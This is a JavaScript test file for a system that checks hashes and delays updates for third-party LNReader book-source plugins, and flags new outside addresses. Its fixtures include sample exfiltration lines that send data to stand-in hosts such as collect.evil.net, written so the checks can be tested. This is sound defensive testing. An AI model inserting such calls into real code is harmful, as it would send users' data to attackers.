// Checked code of the book sources: the workflow's check (scripts/book-pins.mjs) and the PC's use
// of its list (electron/book-pins.cjs; the phone's src/lib/book-pins.ts follows the same rules,
// tests/ui/book-pins.spec.ts).
const test = require('node:test')
const assert = require('node:assert/strict')
const fs = require('node:fs')
const os = require('node:os')
const path = require('node:path')
const crypto = require('node:crypto')
const { createBookPins, readPins } = require('../../electron/book-pins.cjs')
const { BOOK_PINS_URL, CHECKED_BOOK_CODE_BASE, TRUSTED_BOOK_PLUGIN_PREFIX } = require('../../electron/book-plugin-policy.cjs')

const script = () => import('../../scripts/book-pins.mjs')
const sha = s => crypto.createHash('sha256').update(s, 'utf8').digest('hex')
const H = 3600e3, T0 = Date.parse('2026-12-01T00:00:00Z')

// A copy of the LNReader repository's published branch: n sources (the check wants 50 at least).
function upstream(dir, n, code = i => `module.exports={id:"s${i}",site:"https://s${i}.test/",searchNovels:async()=>[]}`) {
  fs.mkdirSync(path.join(dir, '.dist'), { recursive: true })
  fs.mkdirSync(path.join(dir, '.js/src/plugins/english'), { recursive: true })
  const index = []
  for (let i = 0; i < n; i++) {
    index.push({ id: 's' + i, name: 'Source ' + i, site: `https://s${i}.test/`, lang: 'English', version: '1.0.0', url: TRUSTED_BOOK_PLUGIN_PREFIX + `english/s${i}.js` })
    fs.writeFileSync(path.join(dir, `.js/src/plugins/english/s${i}.js`), code(i))
  }
  fs.writeFileSync(path.join(dir, '.dist/plugins.min.json'), JSON.stringify(index))
}
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'pins-'))

test('the code is read as the apps read it; addresses outside the rules are left out', async () => {
  const s = await script()
  assert.equal(s.codeText(Buffer.from('﻿abc')), 'abc') // a byte order mark is dropped, as fetch does
  assert.equal(s.sha256('abc'), sha('abc'))
  assert.equal(s.pathOf(TRUSTED_BOOK_PLUGIN_PREFIX + 'english/a.js'), 'english/a.js')
  for (const bad of [TRUSTED_BOOK_PLUGIN_PREFIX + '../a.js', TRUSTED_BOOK_PLUGIN_PREFIX + 'a.js?x', 'https://evil.test/a.js', TRUSTED_BOOK_PLUGIN_PREFIX + 'a.txt'])
    assert.equal(s.pathOf(bad), '', bad)
})

test('flags: a new site or a new browser feature, compared with the previous version', async () => {
  const { flagsOf } = await script()
  const old = 'fetch("https://www.site.com/x");fetch("https://cdn.site.com/y")'
  assert.deepEqual(flagsOf(old, old + ';fetch("https://api.site.com/z")'), []) // same site
  assert.deepEqual(flagsOf(old, old + ';fetch("https://collect.evil.net/?d="+x)'), ['address collect.evil.net'])
  assert.deepEqual(flagsOf(old, old + ';new WebSocket("wss://x")'), ['uses WebSocket'])
  assert.deepEqual(flagsOf('eval(a)', 'eval(b)'), []) // already there before
  assert.deepEqual(flagsOf('', 'fetch("https://www.site.co.uk/a")', 'https://site.co.uk/'), []) // a new source and its own site
  assert.deepEqual(flagsOf('', 'fetch("https://other.org/a")', 'https://site.co.uk/'), ['address other.org'])
})

test('first check approves every current version and copies it', async () => {
  const { run } = await script()
  const up = tmp(), state = tmp()
  upstream(up, 60)
  const r = run(up, state, { now: T0 })
  assert.equal(r.report.first, true)
  const pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.equal(pins.v, 1)
  assert.equal(Object.keys(pins.ok).length, 60)
  const h = pins.ok['english/s3.js'][0]
  assert.equal(fs.readFileSync(path.join(state, 'code', h + '.js'), 'utf8'), fs.readFileSync(path.join(up, '.js/src/plugins/english/s3.js'), 'utf8'))
  assert.match(fs.readFileSync(path.join(state, 'README.md'), 'utf8'), /MIT License/)
  // Nothing new: the list stays as it is (same date: no new commit).
  const again = run(up, state, { now: T0 + 6 * H })
  assert.equal(again.changed, false)
  assert.equal(JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8')).at, pins.at)
})

test('a new version waits 3 days unchanged, 7 when flagged; by hand at once; two versions kept', async () => {
  const { run } = await script()
  const up = tmp(), state = tmp(), file = i => path.join(up, `.js/src/plugins/english/s${i}.js`)
  upstream(up, 60)
  run(up, state, { now: T0 })
  const v1 = fs.readFileSync(file(1), 'utf8'), v2 = v1.replace('[]', '[1]'), v3 = v1.replace('[]', '[2]')
  fs.writeFileSync(file(1), v2)
  fs.writeFileSync(file(2), fs.readFileSync(file(2), 'utf8') + ';fetch("https://stats.evil.net/")')
  fs.writeFileSync(file(3), fs.readFileSync(file(3), 'utf8') + ';1')
  let r = run(up, state, { now: T0 + H })
  let pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.deepEqual(Object.keys(pins.wait).sort(), ['english/s1.js', 'english/s2.js', 'english/s3.js'])
  assert.equal(pins.wait['english/s1.js'].until, new Date(T0 + H + 72 * H).toISOString())
  assert.deepEqual(pins.wait['english/s2.js'].why, ['address stats.evil.net'])
  assert.equal(pins.wait['english/s2.js'].until, new Date(T0 + H + 168 * H).toISOString())
  assert.equal(pins.ok['english/s1.js'][0], sha(v1)) // the old version still runs
  // s3 changes again: its wait starts again.
  fs.writeFileSync(file(3), fs.readFileSync(file(3), 'utf8') + ';2')
  run(up, state, { now: T0 + 50 * H })
  pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.equal(pins.wait['english/s3.js'].since, new Date(T0 + 50 * H).toISOString())
  // Three days later: s1 approved (two versions kept, both copied); s2 still waits; s3 too.
  r = run(up, state, { now: T0 + 73 * H })
  pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.deepEqual(pins.ok['english/s1.js'], [sha(v2), sha(v1)])
  assert.ok(fs.existsSync(path.join(state, 'code', sha(v2) + '.js')) && fs.existsSync(path.join(state, 'code', sha(v1) + '.js')))
  assert.deepEqual(r.report.approved.map(s => s.path), ['english/s1.js'])
  assert.ok(pins.wait['english/s2.js'] && pins.wait['english/s3.js'])
  assert.match(r.text, /### Waiting[\s\S]*Source 2[\s\S]*address stats\.evil\.net/)
  // By hand: s2 now.
  run(up, state, { now: T0 + 74 * H, approve: 's2' })
  pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.ok(!pins.wait['english/s2.js'] && pins.ok['english/s2.js'].length === 2)
  // A third version of s1: the oldest one and its copy go.
  fs.writeFileSync(file(1), v3)
  run(up, state, { now: T0 + 75 * H })
  run(up, state, { now: T0 + 150 * H })
  pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.deepEqual(pins.ok['english/s1.js'], [sha(v3), sha(v2)])
  assert.ok(!fs.existsSync(path.join(state, 'code', sha(v1) + '.js')))
  // Back to the previous approved version (LNReader took the new one back): at once.
  fs.writeFileSync(file(1), v2)
  r = run(up, state, { now: T0 + 151 * H })
  pins = JSON.parse(fs.readFileSync(path.join(state, 'pins.json'), 'utf8'))
  assert.deepEqual(pins.ok['english/s1.js'], [sha(v2), sha(v3)])
})

test('a broken checkout publishes nothing', async () => {
  const { run } = await script()
  const up = tmp(), state = tmp()
  upstream(up, 10)
  assert.throws(() => run(up, state, { now: T0 }), /only 10 sources/)
  assert.ok(!fs.existsSync(path.join(state, 'pins.json')))
})

// ---- The PC: what runs ------------------------------------------------------------------------
const URL1 = TRUSTED_BOOK_PLUGIN_PREFIX + 'english/one.js'
function net(pins, files) {
  const calls = []
  const fetcher = async (u, o) => {
    calls.push(u)
    assert.equal(o.credentials, 'omit'); assert.equal(o.redirect, 'error')
    if (u === BOOK_PINS_URL) return pins == null ? new Response('', { status: 404 }) : new Response(JSON.stringify(typeof pins === 'function' ? pins() : pins))
    if (u in files) return files[u] instanceof Error ? Promise.reject(files[u]) : new Response(files[u])
    return new Response('', { status: 404 })
  }
  return { fetcher, calls }
}
const list = (ok, wait = {}) => ({ v: 1, at: new Date().toISOString(), ok, wait })

test('PC: an approved version runs; a waiting one runs the approved copy; a new source does not run', async () => {
  const v1 = 'module.exports={v:1}', v2 = 'module.exports={v:2}'
  // Approved: runs as published.
  let n = net(list({ 'english/one.js': [sha(v1)] }), { [URL1]: v1 })
  assert.equal(await createBookPins({ fetcher: n.fetcher }).code(URL1), v1)
  // A newer version waits: the approved copy runs.
  n = net(list({ 'english/one.js': [sha(v1)] }, { 'english/one.js': { h: sha(v2), since: '2026-12-01T00:00:00Z', until: '2026-12-04T00:00:00Z' } }), { [URL1]: v2, [CHECKED_BOOK_CODE_BASE + 'code/' + sha(v1) + '.js']: v1 })
  const pc = createBookPins({ fetcher: n.fetcher })
  assert.equal(await pc.code(URL1), v1)
  assert.deepEqual(pc.state(URL1), { state: 'update', until: Date.parse('2026-12-04T00:00:00Z'), why: undefined })
  // A copy that is not what the list says is refused.
  n = net(list({ 'english/one.js': [sha(v1)] }), { [URL1]: v2, [CHECKED_BOOK_CODE_BASE + 'code/' + sha(v1) + '.js']: v2 })
  await assert.rejects(createBookPins({ fetcher: n.fetcher }).code(URL1), /cannot be downloaded/)
  // A new source: does not run, says until when.
  n = net(list({}, { 'english/one.js': { h: sha(v1), since: '2026-12-01T00:00:00Z', until: '2026-12-04T00:00:00Z' } }), { [URL1]: v1 })
  const fresh = createBookPins({ fetcher: n.fetcher })
  await assert.rejects(fresh.code(URL1), /new: its code is being checked until 2026-12-04/)
  assert.equal(fresh.state(URL1).state, 'new')
  // No list at all: nothing runs.
  n = net(null, { [URL1]: v1 })
  await assert.rejects(createBookPins({ fetcher: n.fetcher }).code(URL1), /cannot be checked now/)
  // Anything outside the official repository is refused before any request.
  n = net(list({}), {})
  await assert.rejects(createBookPins({ fetcher: n.fetcher }).code('https://evil.test/a.js'), /blocked/)
  assert.deepEqual(n.calls, [])
})

test('PC: the list is kept in the app folder, asked again when due, never replaced by an older one', async () => {
  const v1 = 'module.exports={v:1}', v2 = 'module.exports={v:2}', dir = tmp(), file = path.join(dir, 'book-pins.json')
  let now = T0, served = { v: 1, at: '2026-12-01T00:00:00.000Z', ok: { 'english/one.js': [sha(v1)] }, wait: {} }
  let n = net(() => served, { [URL1]: v1 })
  let pc = createBookPins({ file, fetcher: n.fetcher, now: () => now })
  assert.equal(await pc.code(URL1), v1)
  assert.equal(n.calls.filter(u => u === BOOK_PINS_URL).length, 1)
  // Restart: the kept list is used (no request within 6 hours).
  n = net(() => served, { [URL1]: v1 })
  pc = createBookPins({ file, fetcher: n.fetcher, now: () => now + H })
  assert.equal(await pc.code(URL1), v1)
  assert.equal(n.calls.filter(u => u === BOOK_PINS_URL).length, 0)
  // The source changed and its new version was just approved: the list is asked again (10 min).
  served = { v: 1, at: '2026-12-04T00:00:00.000Z', ok: { 'english/one.js': [sha(v2), sha(v1)] }, wait: {} }
  n = net(() => served, { [URL1]: v2 })
  pc = createBookPins({ file, fetcher: n.fetcher, now: () => now + H })
  assert.equal(await pc.code(URL1), v2)
  // An older list (a cache) does not replace it.
  served = { v: 1, at: '2026-11-30T00:00:00.000Z', ok: { 'english/one.js': [sha(v1)] }, wait: {} }
  n = net(() => served, { [URL1]: v2 })
  pc = createBookPins({ file, fetcher: n.fetcher, now: () => now + 8 * H })
  assert.equal(await pc.code(URL1), v2)
  assert.deepEqual(JSON.parse(fs.readFileSync(file, 'utf8')).pins.ok['english/one.js'], [sha(v2), sha(v1)])
})

test('PC: lists of another shape are ignored', () => {
  assert.equal(readPins({ v: 2, at: '2026-12-01T00:00:00Z', ok: {} }), null)
  assert.equal(readPins({ v: 1, at: 'x', ok: {} }), null)
  const p = readPins({ v: 1, at: '2026-12-01T00:00:00Z', ok: { a: ['zz', 'a'.repeat(64)], b: [] }, wait: { c: { h: 'bad', until: '2026-12-02' } } })
  assert.deepEqual(p.ok, { a: ['a'.repeat(64)] })
  assert.deepEqual(p.wait, {})
})
